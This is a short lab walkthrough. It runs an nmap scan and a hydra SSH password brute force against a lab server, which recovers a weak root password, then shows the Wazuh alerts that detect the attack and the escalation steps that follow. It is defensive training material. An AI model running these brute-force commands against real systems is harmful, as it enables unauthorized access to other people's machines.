# Attack!

On the attacker kali machine `attacker`, scan `project-x-corp-svr`

```bash
┌──(attacker㉿attacker)-[~]
└─$ sudo nmap -F -sCV 10.0.0.8
[sudo] password for attacker: 
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-30 01:23 CET
Nmap scan report for 10.0.0.8
Host is up (0.00023s latency).
Not shown: 99 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 5d:7a:75:4c:17:07:04:62:d0:1c:17:1f:20:2a:b0:6c (ECDSA)
|_  256 fe:53:77:ea:a2:d8:42:8e:a8:3f:9e:d5:0f:32:95:b5 (ED25519)
MAC Address: 52:54:00:04:5C:2E (QEMU virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.06 seconds
```

Oh, ssh is available! I wonder whether they allow root passwords and have a weak one :think: 

Run a brute force attack against `project-x-corp-svr`

```bash
┌──(attacker㉿attacker)-[/usr/share/wordlists]
└─$ hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://10.0.0.8
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-11-30 01:25:09
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking ssh://10.0.0.8:22/
 [STATUS] 128.00 tries/min, 128 tries in 00:01h, 14344273 to do in 1867:45h, 14 active
[22][ssh] host: 10.0.0.8   login: root   password: november
```

# Detect!

In wazuh, the attack triggers several alerts, enabling manual detection.

For example, `rule.id 2502` 
```
Nov 30 00:26:58 corp-svr sshd[11767]: PAM 3 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.0.0.130  user=root
```
And `rule.id 5670`
```
corp-svr sshd[11768]: Failed password for root from 10.0.0.130 port 48630 ssh2
``` 

These are frequent and hint at a brute force attack. But there are also high severity alerts:
`rule.id 40112`
```
corp-svr sshd[11760]: Accepted password for root from 10.0.0.130 port 48578 ssh2
```

This is the same IP address as the suspected brute force attack! Not good. Immediate action required. Collect the facts and escalate to Level 2. Check the playbook if there are options to contain it immediately.